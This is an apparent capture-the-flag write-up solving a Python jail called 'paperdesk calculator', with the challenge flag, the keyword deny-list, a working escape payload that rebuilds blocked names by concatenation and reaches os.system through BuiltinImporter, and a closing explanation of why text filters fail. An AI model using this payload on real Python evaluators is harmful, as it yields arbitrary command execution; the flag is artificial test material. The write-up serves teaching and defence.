# paperdesk calculator — solution

```
rectf26{pyj4il_dund3rs_4r3_just_str1ngs}
```

## 1. Map the filter

The jail rejects the words `__`, `import`, `open`, `exec`, `eval`, `system`,
`subprocess`, `popen`, `read`, `globals`, `builtins` and `flag` if they appear
in the line, then runs the line with `exec(compile(src), {})` — real Python,
real builtins.

Every classic pyjail payload dies immediately (`__class__`, `__import__`,
`open('/flag')`). The filter is textual, though, and Python does not care how a
string was built.

## 2. Build the words instead of writing them

```python
u    = '_' + '_'                                     # "__"
subs = getattr(getattr(getattr((), u+'class'+u), u+'base'+u), u+'subclasses'+u)()
bi   = [c for c in subs if getattr(c, u+'name'+u) == 'Builtin'+'Imp'+'orter'][0]
os_  = getattr(bi, 'load_'+'module')('o'+'s')
getattr(os_, 'sys'+'tem')('c'+'at /fl'+'ag')
```

Three details make this work:

* `'Builtin'+'Imp'+'orter'` never contains the substring `import`;
* `_frozen_importlib.BuiltinImporter` is always loaded in a fresh interpreter,
  so `__subclasses__()` finds it without importing anything (the usual payload
  looks for `warnings.catch_warnings`, which is only there if `warnings` was
  imported);
* `'sys'+'tem'` is a string, and a string in a variable is a callable name:
  `getattr(os, 'system')` needs no banned literal.

## 3. Run it

```
$ python3 solution/solve.py
[*] payload is 233 chars, no forbidden literal in the source
paperdesk calculator 1.3 (python 3.12.16)
One expression per line.
> rectf26{pyj4il_dund3rs_4r3_just_str1ngs}
```

## 4. Why this class of filter cannot work

A deny-list over source text is a deny-list over *one* representation of the
program. The same program can be written with concatenation, with `chr()` codes,
with `getattr` and computed names, with `%` formatting — the list would have to
enumerate every expression that evaluates to the forbidden string, which is all
of them. The only structural fixes are: do not expose an evaluator to untrusted
input, or run it in a real sandbox (a separate process with no filesystem and a
syscall filter), not a string filter.

## References

* Python data model, `__subclasses__` and object graph walking:
  <https://docs.python.org/3/reference/datamodel.html>
* Python docs, `getattr` / `BuiltinImporter`:
  <https://docs.python.org/3/library/functions.html#getattr>
  and <https://docs.python.org/3/library/importlib.html#importlib.machinery.BuiltinImporter>
* Pyjail escape catalogue (the genre this is modelled on, and the payloads a
  blocklist has to survive):
  <https://github.com/zardus/ctf-tools> / <https://ctftime.org/writeup/20676>
* OWASP, *Code injection* — why allow-lists beat deny-lists for interpreters:
  <https://owasp.org/www-community/attacks/Code_Injection>
* Python `exec`/`eval` security note:
  <https://docs.python.org/3/library/functions.html#eval>
